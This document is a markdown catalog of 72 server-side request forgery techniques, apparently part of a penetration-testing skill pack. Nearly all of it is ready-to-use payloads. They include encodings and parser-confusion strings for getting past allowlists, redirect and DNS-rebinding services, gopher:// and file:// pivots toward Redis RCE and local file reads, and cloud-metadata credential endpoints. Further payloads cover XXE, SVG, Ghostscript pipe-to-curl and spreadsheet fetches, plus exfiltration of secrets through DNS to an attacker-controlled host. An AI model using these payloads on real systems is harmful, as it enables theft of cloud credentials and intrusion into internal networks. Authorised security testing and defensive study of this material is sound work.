# SSRF Technique Catalog (65+)

The core of this skill. Each entry (`▸`) is a distinct technique with a payload and when
to use it. Grouped A–H. Foundation is PortSwigger Web Security Academy; advanced entries
draw on PayloadsAllTheThings, HackTricks, the PortSwigger
[URL Validation Bypass Cheat Sheet](https://portswigger.net/research/introducing-the-url-validation-bypass-cheat-sheet),
and real bounty/CVE writeups. Replace callbacks with **your own** host; prefer a benign
marker over live-credential dumps in client work.

> Count check: §A 14 · §B 14 · §C 8 · §D 10 · §E 6 · §F 8 · §G 6 · §H 6 = **72**
> distinct techniques. Pick by the context you mapped in `02`; bypass detail in `05`,
> scheme detail in `06`, cloud detail in `04`.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §A — Loopback & internal-address representations

Make the *target string* resolve to loopback/link-local/internal without using the
literal `127.0.0.1`/`localhost` a denylist expects. Which forms work depends on the
resolver/parser (`inet_aton`, WHATWG, library) — `05` explains the discrepancies.

**▸ A1. Canonical loopback forms.** Baseline; try first.
```
http://127.0.0.1/   http://localhost/   http://0.0.0.0/   http://[::1]/
```

**▸ A2. Abbreviated IPv4.** `inet_aton` expands missing octets. ★ `127.1` = `127.0.0.1`.
```
http://127.1/   http://127.0.1/   http://0/        (0 → 0.0.0.0 → localhost on Linux)
```

**▸ A3. Decimal / DWORD integer IP.** The whole address as one base-10 integer.
```
http://2130706433/        (127.0.0.1)
http://2852039166/        (169.254.169.254 — AWS metadata)
http://3232235521/        (192.168.0.1)
```

**▸ A4. DWORD overflow.** Add multiples of 2^32; many parsers mod it back. ★ beats naive
"is it a known internal int" checks.
```
http://45080379393/       (= 127.0.0.1 + 2^32·10)
```

**▸ A5. Octal octets.** Leading-zero octets read as base-8 by `inet_aton`. A JS/Java
validator that reads them as decimal disagrees → bypass (CVE-2026-69192 `ip-address`).
```
http://0177.0.0.1/        http://0177.0.0.01/       http://0300.0250.0.1/   (192.168.0.1)
```

**▸ A6. Hex IP (packed and dotted).**
```
http://0x7f000001/        http://0x7f.0x0.0x0.0x1/   http://0xA9FEA9FE/   (169.254.169.254)
```

**▸ A7. Mixed-base octets.** Combine octal/hex/decimal in one address to dodge format-
specific regexes.
```
http://0x7f.0.0.1/        http://0177.0.0.0x1/       http://127.0x0.0.01/
```

**▸ A8. Binary octets.** Rare but accepted by some libraries.
```
http://01111111.00000000.00000000.00000001/
```

**▸ A9. Zero-padded / class shorthand.** Pad octets or drop them.
```
http://0177.0000.0000.0001/   http://127.000.000.001/   http://127.0.0.0/8-style hosts
```

**▸ A10. IPv6 loopback forms.** Must bracket in a URL. Needs an IPv6-capable client.
```
http://[::1]/   http://[0:0:0:0:0:0:0:1]/   http://[0000::1]/   http://[::]/
```

**▸ A11. IPv6-mapped / -embedded IPv4.** Smuggle an IPv4 inside IPv6 notation.
```
http://[::ffff:127.0.0.1]/   http://[::ffff:7f00:1]/   http://[0:0:0:0:0:ffff:169.254.169.254]/
```

**▸ A12. IPv6 abbreviation, zone-id, and bracket tricks.** Compression + `%25zone`
confuses string denylists.
```
http://[::ffff:a9fe:a9fe]/   http://[fe80::1%25eth0]/   http://[::1]:80\@evil/   (parser confusion, §B)
```

**▸ A13. Enclosed-alphanumeric / unicode-digit hostnames.** Homoglyph digits/letters that
normalize to ASCII after validation. ★ against regex `\d`/ASCII host checks.
```
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ/        (→ example.com)
http://①②⑦.⓪.⓪.①/            (unicode-digit octets; and Thai ๑๒๗ etc.)
```

**▸ A14. `0.0.0.0` → localhost ("0.0.0.0 day").** On macOS/Linux, `0.0.0.0:PORT` reaches
a service bound to `127.0.0.1:PORT`; many denylists only block `127.*`/`localhost`. See
[Oligo 0.0.0.0-day](https://oligo.security/blog/0-0-0-0-day-exploiting-localhost-apis-from-the-browser).
```
http://0.0.0.0:‹internal-port›/
```

---

## §B — Allowlist / denylist & URL-parser confusion

Exploit the gap between the **validator's** URL parse and the **HTTP client's** URL parse.
`05` has the parser-by-parser matrix; these are the catalog entries.

**▸ B1. `userinfo` (`@`) host smuggling.** ★ Validator reads host as the allowed value;
client treats everything before `@` as credentials and connects to the real host after.
```
http://allowed.com@169.254.169.254/        http://169.254.169.254%2f@allowed.com/   (variant)
```

**▸ B2. Multiple `@` / doubled userinfo.** Parsers split on first vs last `@` differently.
```
http://allowed.com@@169.254.169.254/        http://allowed.com@internal@169.254.169.254/
```

**▸ B3. Fragment (`#`) host confusion.** Everything after `#` is a fragment to one parser,
part of the authority to another.
```
http://169.254.169.254#@allowed.com/        http://169.254.169.254#.allowed.com/
http://allowed.com#@169.254.169.254/
```

**▸ B4. Backslash authority break.** `\` is not `/` to RFC parsers but *is* a separator to
browsers/WHATWG and some clients.
```
http://allowed.com\@169.254.169.254/        http://169.254.169.254\.allowed.com/
http://127.1.1.1:80\@127.2.2.2:80/
```

**▸ B5. Suffix/allowlist-substring bypass.** Register/point a host that *contains* the
allowed string as a subdomain.
```
http://169.254.169.254.allowed.com/   (if you can set the DNS)   http://allowed.com.‹evil›/
http://internal-admin.allowed.com/    (if any *.allowed.com resolves internally)
```

**▸ B6. Prefix / attacker-owned-domain bypass.** Allowed string appears but your domain
owns the registrable part.
```
http://allowed.com.‹your-domain›/     http://‹your-domain›/?x=allowed.com
```

**▸ B7. Trailing dot / absolute FQDN.** `host.` is the same host but dodges exact-match
denylists; also defeats some `endsWith` allowlists.
```
http://169.254.169.254./   http://metadata.google.internal./   http://localhost./
```

**▸ B8. Case & format normalization.** Mixed case, `IDNA`, or adding default ports.
```
http://LOCALHOST/   http://Metadata.Google.Internal/   http://169.254.169.254:80/
```

**▸ B9. Whitespace / control-char injection.** Tabs/newlines/unicode line separators split
the host to one parser but not another. ★ regex `^allowed$` bypass via `U+2028/U+2029`.
```
http://allowed.com%09@169.254.169.254/   http://169.254.169.254%0d%0a.allowed.com/
http://evil.com%E2%80%A8allowed.com/     (U+2028 line separator)   http://127.0.0.1%20/
```

**▸ B10. CRLF injection in the URL.** Inject `%0d%0a` to smuggle headers/commands into the
backend request (also enables protocol smuggling into text services).
```
http://169.254.169.254/%0d%0aHost:evil%0d%0a   gopher-like: http://internal:6379/%0d%0aSET%20k%20v%0d%0a
```

**▸ B11. IDN / punycode / homoglyph host.** Unicode host that normalizes post-validation.
```
http://169。254。169。254/   (ideographic dots)   http://xn--‹punycode›/   http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/
```

**▸ B12. Missing-slash / scheme-relative / malformed authority.** Clients tolerate sloppy
URLs validators reject (or vice-versa).
```
http:169.254.169.254/   http:/169.254.169.254/   http:////169.254.169.254/   //169.254.169.254/
```

**▸ B13. PHP `filter_var`/`parse_url` confusion.** `FILTER_VALIDATE_URL` accepts strings
whose effective host differs from what you'd expect.
```
0://169.254.169.254:80;http://allowed.com:80/     http://test???169.254.169.254/
0://evil.com;allowed.com                           http://allowed.com&@169.254.169.254#@allowed.com
```

**▸ B14. Wrapped / encoded value + "fake relative" bypass.** Single/double URL-encode the
forbidden chars, or wrap the URL in base64/JSON the app decodes after validating.
```
http://169.254.169.254/%2561dmin   (double-encoded path)   base64(http://169.254.169.254/) in a param the app b64-decodes then fetches
```

---

## §C — Redirect, DNS rebinding & TOCTOU

Pass the validator with a benign value, then make the *connection* go somewhere else.
★ These beat almost any pure-string allowlist because the validated string isn't the
connected IP.

**▸ C1. Open-redirect chaining.** The app validates your (allowed) URL; that URL is an
open redirect you control the target of → server follows it internally.
```
https://allowed.com/redirect?to=http://169.254.169.254/latest/meta-data/
```

**▸ C2. Self-hosted 30x to internal.** Host a URL that 302s to the internal target; the
fetcher follows redirects.
```
# your server replies: HTTP/1.1 302 Found / Location: http://169.254.169.254/latest/meta-data/
http://‹your-host›/go
```

**▸ C3. 307/308 redirect to preserve method + body.** Needed to carry a `PUT`/`POST` body
(IMDSv2 token, gopher-ish payloads) across the redirect.
```
http://‹your-host›/go307   → 307 → http://169.254.169.254/...   (method+body kept)
https://307.r3dir.me/--to/?url=http://169.254.169.254/latest/meta-data/
```

**▸ C4. DNS rebinding (TTL flip).** A host you control answers a public IP (passes
validation), then flips to `169.254.169.254`/internal on the connect-time lookup.
```
# low-TTL record alternating 1.2.3.4 ↔ 169.254.169.254
http://‹rebind-host›/latest/meta-data/
```

**▸ C5. TOCTOU race.** No rebinding service needed if you can win the race between the
validation lookup and the fetch lookup — run your own authoritative DNS flipping answers,
or flood parallel requests.
```
# resolve #1 (validate) → public; resolve #2 (connect) → internal
```

**▸ C6. Multi-answer / mixed-family DNS.** Return both a public A and an internal A/AAAA;
the validator may check one record while the client connects to another. ★ A host with
only an **AAAA** record bypasses checks built on `gethostbyname()`/A-only logic.
```
# ‹host› → A 1.2.3.4 (validated) + AAAA ::1 (connected)   or round-robin A records
```

**▸ C7. Rebind/redirect-as-a-service.** Public helpers for fast setup (use your own in
real engagements).
```
make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms      (1u.ms rebinder)
‹hash›.302.r3dir.me   /   307.r3dir.me/--to/?url=   (r3dir redirectors)
169.254.169.254.nip.io  /  company.127.0.0.1.nip.io  (nip.io wildcard DNS)
localtest.me  localh.st  *.localhost  (resolve to loopback)
```

**▸ C8. Protocol downgrade via redirect.** Client fixed to `https://`? Redirect it to
`http://` or (if the client supports them) `gopher://`/`file://`.
```
https://‹your-host›/dg  → 302 → gopher://127.0.0.1:6379/_‹redis-payload›
```

---

## §D — Scheme / protocol pivots

Change what the fetch *does*. Viability depends on the client (`01` table). Full payloads
in `06`.

**▸ D1. `file://` local file read.** ★ Instant high-impact when supported.
```
file:///etc/passwd   file:///proc/self/environ   file:///c:/windows/win.ini   file://\\/\\/etc/passwd
```

**▸ D2. `gopher://` raw-TCP smuggling.** Send arbitrary bytes (incl. CRLF) to any TCP
port → Redis/FastCGI/SMTP/DB RCE or injection. The single most powerful SSRF pivot.
```
gopher://127.0.0.1:6379/_‹url-encoded-RESP-commands›
```

**▸ D3. `dict://` service probe / info leak.** Talk line protocols; grab banners, hit
Redis `INFO`.
```
dict://127.0.0.1:6379/INFO   dict://127.0.0.1:11211/stats   dict://‹host›:‹port›/
```

**▸ D4. `ftp://`.** Reach internal FTP, or use for CRLF/port tricks and OOB.
```
ftp://‹user›:‹pass›@127.0.0.1:21/   ftp://‹your-host›:‹port›/  (OOB connect)
```

**▸ D5. `ldap://`.** Reach internal LDAP; also a CRLF-injection carrier into text services.
```
ldap://127.0.0.1:389/   ldap://localhost:11211/%0astats%0aquit   (memcached via LDAP CRLF)
```

**▸ D6. `tftp://` (UDP).** OOB over UDP; reach internal TFTP.
```
tftp://‹your-host›:‹port›/TESTUDPPACKET
```

**▸ D7. `jar://` (Java).** Blind SSRF via Java URL handler; also NTLM/file tricks.
```
jar:http://127.0.0.1!/   jar:https://169.254.169.254!/   jar:ftp://‹host›!/
```

**▸ D8. `netdoc://` (Java).** Read local files where `file://` is filtered.
```
netdoc:///etc/passwd
```

**▸ D9. `http(s)` internal port scan.** Use the HTTP client itself as a scanner (pair with
timing/status oracles, `07`).
```
http://127.0.0.1:22/   http://127.0.0.1:6379/   http://10.0.0.5:8080/   http://169.254.169.254:80/
```

**▸ D10. PHP / language wrappers.** `php://`, `data://`, `expect://`, `phar://` when the
sink is a PHP file function.
```
data://text/plain;base64,‹b64›   php://filter/convert.base64-encode/resource=/etc/passwd   phar://‹uploaded›/x
```

---

## §E — Cloud metadata access (summary; full detail in `04`)

**▸ E1. AWS IMDSv1 (GET-only).** Works when IMDSv1 is still enabled.
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/‹role›
```

**▸ E2. AWS IMDSv2 (token handshake).** When the sink controls method/headers (webhooks,
"custom HTTP") or you chain a 307-redirect that preserves the `PUT`.
```
PUT http://169.254.169.254/latest/api/token   (header: X-aws-ec2-metadata-token-ttl-seconds: 21600)
GET http://169.254.169.254/latest/meta-data/… (header: X-aws-ec2-metadata-token: ‹token›)
```

**▸ E3. GCP metadata.** Requires a header (defeats naive query-only SSRF).
```
http://metadata.google.internal/computeMetadata/v1/   (header: Metadata-Flavor: Google)
.../instance/service-accounts/default/token?recursive=true
```

**▸ E4. Azure IMDS.** `Metadata: true` header + `api-version`.
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01   (header: Metadata: true)
.../metadata/identity/oauth2/token?resource=https://management.azure.com/
```

**▸ E5. ECS/EKS/Lambda container-credential endpoints.** Relative-URI creds + env.
```
http://169.254.170.2/v2/credentials/‹uuid›   http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}
```

**▸ E6. Kubernetes / recursive dumps / other clouds.** k8s API, kubelet, and non-AWS
clouds.
```
GCP dump: .../computeMetadata/v1/?recursive=true&alt=json   (Metadata-Flavor: Google)
k8s:  https://kubernetes.default.svc/   kubelet: https://‹node›:10250/pods
DO:   http://169.254.169.254/metadata/v1.json
Alibaba: http://100.100.100.200/latest/meta-data/   Oracle: http://192.0.0.192/opc/v1/instance/
```

---

## §F — Parser/format-specific SSRF primitives

Entry-point-dependent (`02`). These are the catalog forms.

**▸ F1. SVG remote reference.** `<image>/<use>/<feImage>` with `xlink:href`/`href` fetches
server-side when the SVG is rasterized.
```xml
<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="http://169.254.169.254/latest/meta-data/" width="1000" height="1000"/></svg>
```

**▸ F2. XXE → SSRF.** External/parameter entity fetches the metadata/internal URL.
```xml
<!DOCTYPE r [ <!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]><r>&x;</r>
```

**▸ F3. HTML-to-PDF/image resource fetch.** Any resource tag in rendered HTML (`02` §5).
```html
<iframe src="http://169.254.169.254/latest/meta-data/" width="1000" height="1000"></iframe>
```

**▸ F4. ImageMagick `url:`/MSL coder.** Malicious MVG/SVG/MSL triggers a fetch/read.
```
image over 0,0 0,0 'url:http://169.254.169.254/latest/meta-data/'
```

**▸ F5. ffmpeg playlist/concat.** `.m3u8`/concat demuxer fetches a URL or reads a file.
```
#EXTM3U
#EXTINF:1.0
http://169.254.169.254/latest/meta-data/
```

**▸ F6. Ghostscript / PostScript.** `(%pipe%…)`/`.libfile`/`run` in EPS/PDF thumbnailing.
```
%!PS  ( %pipe%curl http://‹your-host›/ ) (w) file   (CVE-2018-16509 / CVE-2023-36664 family)
```

**▸ F7. OOXML external relationship.** DOCX/XLSX relationship or external data connection.
```xml
<Relationship Id="r1" Target="http://169.254.169.254/latest/meta-data/" TargetMode="External"/>
```

**▸ F8. Spreadsheet server-side formula fetch.** CSV/XLSX imported and evaluated server-
side.
```
=WEBSERVICE("http://169.254.169.254/latest/meta-data/")   =IMPORTXML("http://‹your-host›/","//a")
```

---

## §G — Blind / OOB / oracle techniques

Full workflow in `07`.

**▸ G1. DNS-only canary confirm.** A DNS hit (even with no HTTP) proves the server
resolved your host → SSRF confirmed under egress filtering.
```
http://‹ID›.‹your-collab›/   (watch DNS log)
```

**▸ G2. Timing port scan.** Latency distinguishes open/closed/filtered internal ports.
```
# compare http://10.0.0.5:22 vs :1 ; average samples
```

**▸ G3. Status/error-differential scan.** `200`/`302`/`500`/connection-refused text maps
open vs closed hosts/ports.
```
http://10.0.0.0-254:80/   (bucket responses by status/error)
```

**▸ G4. Error-message response leak.** Coax the parser into echoing part of the internal
response / resolved IP in an error.
```
http://169.254.169.254/latest/meta-data/   → "Expected image, got: <html>..."   (semi-blind read)
```

**▸ G5. DNS-exfil of a partial read.** Encode a leaked value into a DNS label to your
authoritative server (works even when HTTP egress is blocked).
```
# via gopher/XXE param-entity: http://‹b64-of-secret›.‹your-collab›/
```

**▸ G6. Field-leak oracle.** The app extracts one field from the fetched doc (title/OG/
image dimensions) — host a resource whose field encodes the answer (`01` §3, `02` §4).
```
# your page <title> returns the internal response you proxied; or image WxH encodes a bit
```

---

## §H — Delivery & advanced

**▸ H1. Header-based SSRF.** `Host`/`X-Forwarded-Host`/`Referer`/`Forwarded` drive a
server-side fetch or routing decision (`02` §9).
```
X-Forwarded-Host: 169.254.169.254     Host: ‹your-host›   (reset-link poisoning)
```

**▸ H2. OAuth/OIDC fetch abuse.** `request_uri`, `jwks_uri`, `sector_identifier_uri`, SAML
metadata URL (`02` §10).
```
?request_uri=http://169.254.169.254/latest/meta-data/   &jwks_uri=http://‹your-host›/jwks
```

**▸ H3. Encoding / double-encoding of forbidden chars.** When a WAF keys on literal
`169.254` or `metadata`, encode it (and combine with §A numeric forms).
```
http://%31%36%39.254.169.254/   http://169.254.169.254/latest/%6d%65%74%61-data/
```

**▸ H4. Value wrapping / second-order.** Inject the URL where it's stored now and fetched
later (second-order SSRF), or where it's decoded (base64/JSON/`\u`) after validation.
```
# save webhook="http://169.254.169.254/..." now; it's fetched by a worker later (often unfiltered)
```

**▸ H5. WebSocket / SSE / GraphQL upstream.** Point a configurable upstream/stitch/export
URL at internal.
```
graphql: { field @export(url:"http://169.254.169.254/") }   ws upstream: ws://10.0.0.5:/
```

**▸ H6. SSRF → SSRF chaining / open-proxy pivot.** Use a reachable internal proxy/fetcher
(found via the first SSRF) to reach deeper, or chain redirect → gopher for RCE.
```
first SSRF → http://internal-proxy/?url=http://‹deeper-internal›/   →  →  gopher RCE
```

---

## Choosing fast

- Know it fetches, blocked by a denylist? → §A (encodings) then §B (parser confusion).
- Allowlist ("only allowed.com")? → §B1–B6 + §C (redirect/rebinding — the reliable win).
- In-band and it reaches metadata? → §E + `04`.
- Blind? → §G (confirm + scan) then §D2 gopher (`06`) for RCE.
- Scheme fixed / need a file or a protocol? → §D + `06`.
- It's a renderer/parser (PDF/SVG/media/XML)? → §F + `02` §5–§7.
